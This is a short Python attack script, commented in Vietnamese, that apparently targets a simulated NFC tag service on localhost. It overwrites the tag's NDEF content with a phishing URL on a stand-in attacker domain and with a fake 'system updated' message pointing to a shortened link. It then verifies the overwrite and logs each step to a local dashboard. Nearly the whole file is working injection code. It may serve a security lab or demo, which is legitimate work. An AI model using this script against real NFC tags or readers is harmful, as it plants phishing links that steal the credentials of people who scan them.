#!/usr/bin/env python3
"""NFC NDEF Injector — ghi đè content thẻ NFC bằng payload giả mạo"""

import socket, json, time, requests
from colorama import Fore, init
init(autoreset=True)

NFC_HOST  = '127.0.0.1'
NFC_PORT  = 6011
DASHBOARD = 'http://localhost:8080/api/log'

PAYLOADS = {
    'phishing_url'  : ('URI',  'https://evil.attacker.com/steal-credentials'),
    'malicious_text': ('TEXT', 'Hệ thống đã cập nhật. Truy cập: bit.ly/fake'),
}

def log_dashboard(proto, msg, cls):
    try:
        requests.post(DASHBOARD, json={
            't': time.strftime('%H:%M:%S'),
            'proto': proto, 'msg': msg, 'cls': cls
        }, timeout=0.5)
    except:
        pass

def inject(ptype: str):
    pinfo = PAYLOADS[ptype]
    # Gửi dạng text thay vì ndef bytes (không cần thư viện ndef)
    s = socket.socket(); s.settimeout(3)
    s.connect((NFC_HOST, NFC_PORT))
    if pinfo[0] == 'URI':
        payload = {'cmd': 'WRITE_NDEF', 'uri': pinfo[1]}
    else:
        payload = {'cmd': 'WRITE_NDEF', 'text': pinfo[1]}
    s.send(json.dumps(payload).encode())
    resp = json.loads(s.recv(512).decode())
    s.close()
    return resp

def verify_ndef():
    s = socket.socket(); s.settimeout(2)
    s.connect((NFC_HOST, NFC_PORT))
    s.send(json.dumps({'cmd': 'READ_NDEF'}).encode())
    verify = json.loads(s.recv(2048).decode()); s.close()
    return verify

print(f'{Fore.RED}=== NFC NDEF Injection Attack ===\n')
log_dashboard('SYSTEM', '[ATTACK START] NDEF Injection — overwriting NFC tag content', 'ATTACK')

for ptype in ['phishing_url', 'malicious_text']:
    pinfo = PAYLOADS[ptype]
    print(f'{Fore.RED}[INJECT] Overwriting with: {ptype} → {pinfo[1][:50]}')

    # ── Log trước khi inject ──
    log_dashboard('NFC',
        f'[NDEF INJECT] Attempting overwrite type={ptype}',
        'ATTACK')

    r = inject(ptype)
    print(f'{Fore.RED}[INJECT] Result: {r}')

    # Xác minh
    try:
        verify = verify_ndef()
        records = verify.get('records', [])
        print(f'{Fore.RED}[VERIFY] New NDEF: {records}\n')
        # ── Log inject thành công ──
        log_dashboard('NFC',
            f'[NDEF INJECT SUCCESS] Tag overwritten with {ptype}: {pinfo[1][:60]}',
            'INJECT')
    except Exception as e:
        print(f'{Fore.RED}[VERIFY] Error: {e}\n')

    time.sleep(0.5)